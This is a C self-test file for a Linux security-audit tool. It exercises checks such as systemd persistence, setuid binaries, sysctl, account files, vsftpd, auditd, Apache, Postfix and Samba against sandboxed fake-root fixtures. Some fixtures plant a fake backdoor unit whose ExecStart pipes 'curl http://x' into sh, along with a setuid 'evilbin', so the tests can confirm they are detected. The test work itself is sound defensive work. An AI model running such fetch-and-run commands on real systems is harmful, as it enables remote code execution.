/* selftest_fix20261212n_b.c — 2026-12-12n deep10 分片 B 回归组：media cp 口径/链接、kernel cp WARN、
 * persistence/setuid 门、required 预声明、sysctl 落盘、unattended 序、
 * root_lock 首行、vsftpd 严格、permissions、auditd、整文件覆写等。
 * 全部夹具在 mkdtemp 沙箱 fake-root 内，经 registry 按 id 找检查项。 */
#include <stdio.h>
#include "selftest.h"
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>

#include "../src/util.h"
#include "../src/config.h"
#include "../src/core/registry.h"
#include "../src/core/txn.h"
#include "../src/engine/engine.h"
#include "../src/vendor/linux/checks.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;
static char g_sandbox[PATH_MAX];
static char g_vroot[PATH_MAX];
static FILE *g_devnull = NULL;
static int g_bkseq = 0;
static int g_cfgseq = 0;

int fix20261212n_b_selftest_failures(void) { return g_fail; }
int fix20261212n_b_selftest_skips(void) { return g_skip; }

#ifndef _WIN32
#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

static char *spath(const char *rel) { char *p = str_fmt("%s/%s", g_sandbox, rel); spath_register(p); return p; }
static char *vpath(const char *abs) { return str_fmt("%s%s", g_vroot, abs); }

static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "selftest_fix20261212n_b: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}
static void vwfile(const char *abs, const char *content)
{
    char *p = vpath(abs);
    wfile(p, content);
    free(p);
}
static void set_cfg(const char *text)
{
    char name[32];
    snprintf(name, sizeof(name), "cfg%d.conf", g_cfgseq++);
    char *p = spath(name);
    wfile(p, text);
    if (cfg_load(p) != 0) { fprintf(stderr, "selftest_fix20261212n_b: cfg_load failed\n"); exit(1); }
    spath_release(p);
}
static void reset_env(void)
{
    rm_rf(g_vroot);
    mkdir_p(g_vroot, 0755);
    cfg_reset();
    set_cfg("[core]\n"
            "destructive = false\n"
            "quarantine_enabled = true\n"
            "[profile.effective]\n"
            "checks.debian_security_sources.expected_values.security_suite =\n");
}
static const struct check_item *find_item(const char *id)
{
    int n = 0;
    const struct check_item *all = registry_platform_all("linux", &n);
    for (int i = 0; i < n; i++)
        if (strcmp(all[i].id, id) == 0) return &all[i];
    return NULL;
}
static int scan_has_status(const struct check_item *it, int status, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (f.v[i].status == status && strstr(f.v[i].detail, needle)) found = 1;
    findings_free(&f);
    return found;
}
static int scan_has(const struct check_item *it, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (strstr(f.v[i].detail, needle)) found = 1;
    findings_free(&f);
    return found;
}
static int scan_status(const struct check_item *it)
{
    struct findings f = {0};
    it->scan(&f);
    int s = findings_status(&f);
    findings_free(&f);
    return s;
}
/* dry-run fix：返回 fix 返回码，动作数经 n_out 带出。 */
static int fix_dry(const struct check_item *it, int *n_out)
{
    char bkname[64];
    snprintf(bkname, sizeof(bkname), "bk%d", g_bkseq++);
    char *bd = spath(bkname);
    struct txn_round *r = txn_round_begin(bd, g_devnull);
    spath_release(bd);
    struct txn *t = txn_new(r, it->id, 1);
    int rc = t ? it->fix(t) : -99;
    if (n_out) *n_out = t ? txn_action_count(t) : -1;
    if (t) txn_free(t);
    txn_round_end(r);
    return rc;
}


static void cfg_ev(const char *extra)
{
    char buf[2048];
    snprintf(buf, sizeof(buf),
             "[core]\ndestructive = false\nquarantine_enabled = true\n"
             "[profile.effective]\n%s\n", extra);
    set_cfg(buf);
}

static void test_media_cp(void)
{
    reset_env();
    cfg_ev("checks.media_files.expected_values.cp_media = true");
    set_cfg("[core]\ndestructive = true\nquarantine_enabled = true\n"
            "[linux.files]\nmedia_scan_dirs = /home /srv\n"
            "[profile.effective]\nchecks.media_files.expected_values.cp_media = true\n");
    vwfile("/home/user/Music/a.mp3", "x");
    vwfile("/home/user/pic.jpg", "x");
    vwfile("/home/user/Desktop/stanlee.jpg", "x");
    vwfile("/srv/ftp/song.mp3", "x");
    char *lp = vpath("/home/user/link.mp3");
    CHECK(symlink("/nonexistent/target.mp3", lp) == 0);
    free(lp);
    const struct check_item *it = find_item("media_files");
    CHECK(it != NULL);
    CHECK(scan_has_status(it, F_FAIL, "a.mp3"));
    CHECK(scan_has_status(it, F_FAIL, "link.mp3"));
    CHECK(scan_has_status(it, F_WARN, "pic.jpg"));
    /* deep12 A-P2-12：排除区媒体 WARN 明示，不进 FAIL/fix。 */
    CHECK(scan_has_status(it, F_WARN, "stanlee.jpg"));
    CHECK(scan_has_status(it, F_WARN, "/srv/ftp/song.mp3"));
    CHECK(!scan_has_status(it, F_FAIL, "stanlee.jpg"));
    int n = -1;
    CHECK(fix_dry(it, &n) == 0);
    CHECK(n == 2); /* a.mp3 + link 本身，不碰 /srv/Desktop/图片 */
}

static void test_kernel_cp(void)
{
    reset_env();
    cfg_ev("checks.kernel_modules.expected_values.cp_kernel = true");
    vwfile("/etc/modules", "usb-storage\nsquashfs\ntipc\n");
    const struct check_item *it = find_item("kernel_modules");
    CHECK(scan_has_status(it, F_WARN, "usb-storage"));
    CHECK(scan_has_status(it, F_FAIL, "tipc"));
    const struct check_item *usb = find_item("usb_storage_disabled");
    CHECK(scan_has_status(usb, F_WARN, "usb-storage"));
    int n = -1;
    CHECK(fix_dry(usb, &n) == 2 && n == 0);
}

static void test_persistence_setuid(void)
{
    reset_env();
    vwfile("/etc/systemd/system/backup.service",
           "[Unit]\nDescription=curl backup\n# ExecStart=/tmp/evil\n"
           "[Service]\nExecStart=/usr/bin/rsync -a /home /backup\n");
    vwfile("/etc/systemd/system/evil.service",
           "[Service]\nExecStart=/bin/sh -c \"curl http://x|sh\"\n");
    vwfile("/etc/systemd/system/vsftpd.service",
           "[Service]\nExecStart=/usr/sbin/vsftpd /tmp/vsftpd.conf\n");
    const struct check_item *it = find_item("persistence_systemd");
    CHECK(scan_has_status(it, F_FAIL, "evil.service"));
    CHECK(!scan_has(it, "backup.service"));
    /* deep14 B：vsftpd 未声明 required 时 /tmp Exec 单元按后门判定 */
    CHECK(scan_has_status(it, F_FAIL, "vsftpd.service"));
    int n = -1;
    CHECK(fix_dry(it, &n) == 2 && n == 0); /* 无 destructive 门 */
    set_cfg("[core]\ndestructive = true\nquarantine_enabled = true\n");
    CHECK(fix_dry(it, &n) == 0 && n >= 4); /* kill/stop/disable/quarantine+daemon-reload */

    reset_env();
    vwfile("/usr/sbin/exim4", "x");
    vwfile("/usr/bin/evilbin", "x");
    char *p1 = vpath("/usr/sbin/exim4");
    char *p2 = vpath("/usr/bin/evilbin");
    chmod(p1, 02755); chmod(p2, 04755);
    free(p1); free(p2);
    const struct check_item *su = find_item("setuid");
    CHECK(scan_has_status(su, F_FAIL, "evilbin"));
    CHECK(!scan_has_status(su, F_FAIL, "exim4"));
    CHECK(fix_dry(su, &n) == 2 && n == 0);
    set_cfg("[core]\ndestructive = true\n");
    CHECK(fix_dry(su, &n) == 0 && n >= 1);
}

static void test_required(void)
{
    reset_env();
    cfg_ev("checks.required_services.expected_values.required_services = vsftpd,ssh\n"
           "checks.required_software.expected_values.required_software = chromium");
    const struct check_item *rs = find_item("required_services");
    CHECK(scan_has_status(rs, F_FAIL, "vsftpd"));
    const struct check_item *rw = find_item("required_software");
    CHECK(scan_status(rw) == F_FAIL);
    reset_env();
    CHECK(scan_has_status(rs, F_WARN, "未验证"));
    CHECK(scan_has_status(rw, F_WARN, "未验证"));
}

static void test_sysctl_unattended(void)
{
    reset_env();
    cfg_ev("checks.sysctl.expected_values.net.ipv4.tcp_syncookies = 1");
    vwfile("/proc/sys/kernel/randomize_va_space", "2\n");
    vwfile("/proc/sys/net/ipv4/tcp_syncookies", "1\n");
    vwfile("/etc/sysctl.conf", "# kernel.randomize_va_space = 2\nkernel.randomize_va_space = 0\nnet.ipv4.tcp_syncookies = 0\n");
    const struct check_item *aslr = find_item("aslr_enabled");
    CHECK(scan_status(aslr) == F_FAIL);
    const struct check_item *sys = find_item("sysctl");
    CHECK(scan_has_status(sys, F_FAIL, "落盘值 0"));
    int n = -1;
    CHECK(fix_dry(sys, &n) == 0);

    reset_env();
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "APT::Periodic::Update-Package-Lists \"1\";\nAPT::Periodic::Unattended-Upgrade \"1\";\n");
    vwfile("/etc/apt/apt.conf.d/99override",
           "APT::Periodic::Update-Package-Lists \"0\";\n");
    const struct check_item *uu = find_item("unattended_upgrades");
    CHECK(scan_status(uu) == F_FAIL);
}

static void test_accounts(void)
{
    reset_env();
    vwfile("/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
           "evil:x:999:999:Evil:/home/evil:/bin/bash\n"
           "briar:x:1001:1001:Briar:/home/briar:/bin/bash\n");
    vwfile("/etc/group", "sudo:x:27:alice\ndev:x:1005:\n");
    vwfile("/etc/shadow",
           "root::19000:0:99999:7:::\n"
           "root:!:19000:0:99999:7:::\n"
           "alice:$6$x:20000:0:90:7:::\n"
           "briar:!$6$x:19000:0:99999:7:::\n");
    const struct check_item *rl = find_item("root_lock");
    CHECK(scan_has_status(rl, F_FAIL, "重复"));
    CHECK(scan_has_status(rl, F_FAIL, "密码为空"));
    const struct check_item *dup = find_item("duplicate_ids");
    CHECK(scan_has(dup, "shadow"));
    set_cfg("[linux.accounts]\nexpected_users = alice,briar\n"
            "required_group_members = alice:dev\n");
    const struct check_item *users = find_item("users");
    CHECK(scan_has_status(users, F_FAIL, "evil"));
    const struct check_item *gm = find_item("group_members");
    /* alice 主组 1000 不在 dev 成员表 -> FAIL（主组口径分离） */
    CHECK(scan_status(gm) == F_FAIL);
    const struct check_item *pa = find_item("user_password_age");
    CHECK(scan_has_status(pa, F_FAIL, "briar"));
}

static void test_vsftpd_permissions(void)
{
    reset_env();
    vwfile("/etc/os-release", "ID=linuxmint\nVERSION_ID=\"21.2\"\n");
    vwfile("/etc/linuxmint/info", "RELEASE=21.2\n");
    set_cfg("[scenario]\nrequired_services = vsftpd\n");
    vwfile("/etc/vsftpd.conf",
           "anonymous_enable = YES\nlocal_enable=NO\nanon_root=/var/ftp/\n");
    const struct check_item *vs = find_item("mint_vsftpd_anon");
    CHECK(scan_status(vs) == F_FAIL); /* 空格写法不识别 */
    vwfile("/etc/vsftpd.conf",
           "anonymous_enable=YES\nlocal_enable=NO\nanon_root=/var/ftp/\n");
    vwfile("/var/ftp/.keep", "");
    CHECK(!scan_has_status(vs, F_FAIL, "anon_root"));
    int n = -1;
    if (geteuid() == 0) {
        CHECK(fix_dry(vs, &n) == 2 && n == 0); /* 全对不 mkdir/reload（deep12 A-S-3） */
    } else {
        /* 非 root：假根 /var/ftp 属主=euid≠root，scan 如实 WARN 属主，
         * fix 排 mkdir/chmod 且沙箱下不 chown（skip 原因明示），
         * 不得冒充全对 return 2。 */
        CHECK(scan_has_status(vs, F_WARN, "属主"));
        ccs_fix_skip_reason_clear();
        CHECK(fix_dry(vs, &n) == 0 && n >= 1);
        CHECK(ccs_fix_skip_reason() &&
              strstr(ccs_fix_skip_reason(), "属主非 root"));
    }

    reset_env();
    vwfile("/etc/shadow", "root:!:19000:0:99999:7:::\n");
    char *p = vpath("/etc/shadow");
    chmod(p, 0600);
    free(p);
    const struct check_item *perm = find_item("permissions");
    CHECK(scan_has_status(perm, F_FAIL, "缺失"));
    CHECK(!scan_has_status(perm, F_FAIL, "宽于基线"));
    CHECK(getuid() == 0 || scan_has_status(perm, F_FAIL, "属主"));
}

static void test_auditd_banners_desktop(void)
{
    reset_env();
    vwfile("/etc/audit/auditd.conf",
           "space_left_action = email\nadmin_space_left_action = halt\nmax_log_file_action = keep_logs\n");
    const struct check_item *au = find_item("auditd_config");
    CHECK(scan_status(au) == F_FAIL);
    vwfile("/etc/audit/auditd.conf",
           "space_left_action = syslog\naction_mail_acct = root\nadmin_space_left_action = syslog\nmax_log_file_action = keep_logs\nmax_log_file = 32\nnum_logs = 5\nspace_left = 75\nadmin_space_left = 50\ndisk_full_action = syslog\ndisk_error_action = syslog\n");
    CHECK(scan_status(au) != F_FAIL);

    reset_env();
    vwfile("/etc/issue", "Authorized use only.\n");
    vwfile("/etc/issue.net", "Authorized use only.\n");
    vwfile("/etc/motd", "Welcome to the lab.\n");
    const struct check_item *bn = find_item("login_banners");
    int n = -1;
    CHECK(fix_dry(bn, &n) == 0 && n == 1); /* deep14 C：追加授权文案，不整文件覆写 motd */

    reset_env();
    vwfile("/etc/lightdm/lightdm.conf",
           "[LightDM]\n[Seat:*]\nautologin-user=alice\nallow-guest=true\n[Other]\nallow-guest=true\n");
    const struct check_item *da = find_item("desktop_autologin");
    CHECK(fix_dry(da, &n) == 0 && n >= 1);
}

static void test_profiles_config(void)
{
    /* cp 画像预声明/收窄直接读模板（源码树相对路径，ST_RUN 需源码树） */
    const char *files[] = {"configs/profiles/cp-mint.conf",
                           "configs/profiles/cp-debian.conf",
                           "configs/cp-debian-baked.conf", NULL};
    for (int i = 0; files[i]; i++) {
        char *c = NULL;
        CHECK(eng_read(files[i], &c, NULL) == 0 && c);
        if (!c) continue;
        CHECK(strstr(c, "checks.media_files.expected_values.cp_media = true") != NULL);
        CHECK(strstr(c, "checks.kernel_modules.expected_values.cp_kernel = true") != NULL);
        /* deep14 B：安全栈回 cp-core，不再降档 */
        CHECK(strstr(c, "checks.security_tools.fix_tier_override = cp-aggressive") == NULL);
        CHECK(strstr(c, "checks.fail2ban.fix_tier_override = cp-aggressive") == NULL);
        CHECK(strstr(c, "checks.auditd_config.fix_tier_override = cp-aggressive") == NULL);
        CHECK(strstr(c, "checks.aide_integrity.fix_tier_override = cp-core") != NULL);
        CHECK(strstr(c, "cp_destructive = true") != NULL);
        CHECK(strstr(c, "checks.time_synchronization.fix_tier_override = cp-aggressive") != NULL);
        free(c);
    }
    char *c = NULL;
    /* deep14 B 画像不串台 + deep23：DM 不预声明为必需服务；
     * cp-mint=apache2，cp-debian=ssh/postfix，scenario 覆盖本层 */
    CHECK(eng_read("configs/profiles/cp-mint.conf", &c, NULL) == 0 && c &&
          strstr(c, "required_services = apache2\n") != NULL &&
          strstr(c, "required_services = apache2 lightdm") == NULL &&
          strstr(c, "required_services = vsftpd") == NULL &&
          strstr(c, "apache_harden = true") != NULL &&
          strstr(c, "allowed_packages = wireshark") != NULL);
    free(c); c = NULL;
    CHECK(eng_read("configs/profiles/cp-debian.conf", &c, NULL) == 0 && c &&
          strstr(c, "required_services = ssh postfix\n") != NULL &&
          strstr(c, "required_services = ssh postfix gdm3") == NULL &&
          strstr(c, "required_services = apache2") == NULL &&
          strstr(c, "postfix_harden = true") != NULL &&
          strstr(c, "required_software = chromium") != NULL);
    free(c);
}

static void test_deep14_b(void)
{
    int n = -1;
    /* P0-1 cp 门：destructive=false + cp_destructive EV 放行 systemd 后门 */
    reset_env();
    cfg_ev("checks.persistence_systemd.expected_values.cp_destructive = true");
    vwfile("/etc/systemd/system/evil.service",
           "[Service]\nExecStart=/bin/sh -c \"curl http://x|sh\"\n");
    const struct check_item *ps = find_item("persistence_systemd");
    CHECK(fix_dry(ps, &n) == 0 && n >= 3);
    /* P0-4 身份 oracle：ID=debian + 残留 linuxmint/info 不串台 */
    reset_env();
    vwfile("/etc/os-release", "ID=debian\nVERSION_ID=\"12\"\n");
    vwfile("/etc/linuxmint/info", "RELEASE=21.2\n");
    CHECK(ccs_distro_kind() == 2);
    vwfile("/etc/os-release", "ID=linuxmint\nVERSION_ID=\"21.2\"\n");
    CHECK(ccs_distro_kind() == 1);
    /* Apache 加固 EV：ServerTokens/Indexes FAIL + fix 排队 */
    reset_env();
    cfg_ev("checks.svc_config.expected_values.apache_harden = true\n"
           "checks.svc_config.expected_values.scope = warn-only");
    vwfile("/etc/apache2/conf-available/security.conf",
           "ServerTokens OS\nServerSignature On\nTraceEnable On\n");
    vwfile("/etc/apache2/apache2.conf",
           "<Directory /var/www/>\nOptions Indexes FollowSymLinks\n</Directory>\n");
    const struct check_item *svc = find_item("svc_config");
    CHECK(scan_has_status(svc, F_FAIL, "ServerTokens"));
    CHECK(scan_has_status(svc, F_FAIL, "Indexes"));
    CHECK(fix_dry(svc, &n) == 0 && n >= 3);
    /* Postfix mynetworks：harden EV FAIL+fix；cp 无 EV 不碰 */
    reset_env();
    cfg_ev("checks.mta_local_only.expected_values.postfix_harden = true");
    vwfile("/etc/postfix/main.cf",
           "inet_interfaces = loopback-only\nmynetworks = 192.168.1.0/24\n");
    const struct check_item *mta = find_item("mta_local_only");
    CHECK(scan_has_status(mta, F_FAIL, "mynetworks"));
    CHECK(fix_dry(mta, &n) == 0 && n >= 1);
    reset_env();
    cfg_ev("checks.persistence_systemd.expected_values.cp_destructive = true");
    vwfile("/etc/postfix/main.cf",
           "inet_interfaces = loopback-only\nmynetworks = 192.168.1.0/24\n");
    CHECK(fix_dry(mta, &n) == 2 && n == 0);
    /* Samba guest 映射 */
    reset_env();
    vwfile("/etc/samba/smb.conf",
           "[global]\nmap to guest = bad user\n[share]\npath = /srv/share\nguest ok = no\n");
    const struct check_item *smb = find_item("samba_shares");
    CHECK(scan_has_status(smb, F_FAIL, "map to guest"));
    CHECK(scan_has_status(smb, F_FAIL, "restrict anonymous"));
    CHECK(fix_dry(smb, &n) == 0 && n >= 1);
    /* vsftpd 未声明：匿名三键只 WARN 不 FAIL，fix 不拉起（无 danger 时跳过） */
    reset_env();
    vwfile("/etc/os-release", "ID=linuxmint\n");
    vwfile("/etc/linuxmint/info", "RELEASE=21.2\n");
    vwfile("/etc/vsftpd.conf", "anonymous_enable=NO\nlocal_enable=YES\n");
    const struct check_item *vs = find_item("mint_vsftpd_anon");
    CHECK(!scan_has_status(vs, F_FAIL, "anonymous_enable"));
    CHECK(fix_dry(vs, &n) == 2);
    /* FIX_ORDER：mint_vsftpd_anon 在 firewall/updates 之前 */
    CHECK(registry_fix_order_index("mint_vsftpd_anon") <
          registry_fix_order_index("firewall"));
    CHECK(registry_fix_order_index("mta_local_only") <
          registry_fix_order_index("updates"));
}

void run_fix20261212n_b_selftests(void)
{
#ifndef _WIN32
    char tmpl[] = "/tmp/ccs-selftest-fix20261212n-b-XXXXXX";
    char *sb = mkdtemp(tmpl);
    if (!sb) { g_fail++; printf("FAIL mkdtemp\n"); return; }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", sb);
    snprintf(g_vroot, sizeof(g_vroot), "%s/vroot", sb);
    mkdir_p(g_vroot, 0755);
    g_devnull = fopen("/dev/null", "w");
    char *root_env = str_fmt("CCS_AUDIT_ROOT=%s", g_vroot);
    putenv(root_env);
    test_media_cp();
    test_kernel_cp();
    test_persistence_setuid();
    test_required();
    test_sysctl_unattended();
    test_accounts();
    test_vsftpd_permissions();
    test_auditd_banners_desktop();
    test_profiles_config();
    test_deep14_b();
    cfg_reset();
    unsetenv("CCS_AUDIT_ROOT");
    free(root_env);
    rm_rf(g_sandbox);
    if (g_devnull) fclose(g_devnull);
    printf("fix20261212n_b: %d PASS, %d FAIL, %d SKIP\n", g_pass, g_fail, g_skip);
#endif
}
#endif /* _WIN32 */
